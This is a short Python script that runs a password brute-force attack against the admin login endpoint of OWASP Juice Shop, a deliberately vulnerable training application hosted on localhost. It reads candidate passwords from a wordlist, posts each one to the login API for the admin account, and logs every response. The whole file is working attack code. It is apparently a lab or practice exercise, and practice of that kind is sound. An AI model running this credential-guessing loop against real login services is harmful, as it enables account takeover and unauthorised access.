import requests

url = "http://localhost:3000/rest/user/login"
email = "admin@juice-sh.op"

with open("wordlist.txt", "r") as f: 
    passwords = [line.strip() for line in f if line.strip()]


with open("results.txt", "w") as f:
    for i, password in enumerate(passwords, start=1):
        response = requests.post(
            url,
            json={"email": email,
                "password": password},
            timeout=3
        )
        
        f.write(f"Attempt: {i}\n")
        f.write(f"Status code: {response.status_code}\n")
        f.write(f"Response: {response.text}\n")
        f.write("="*36)


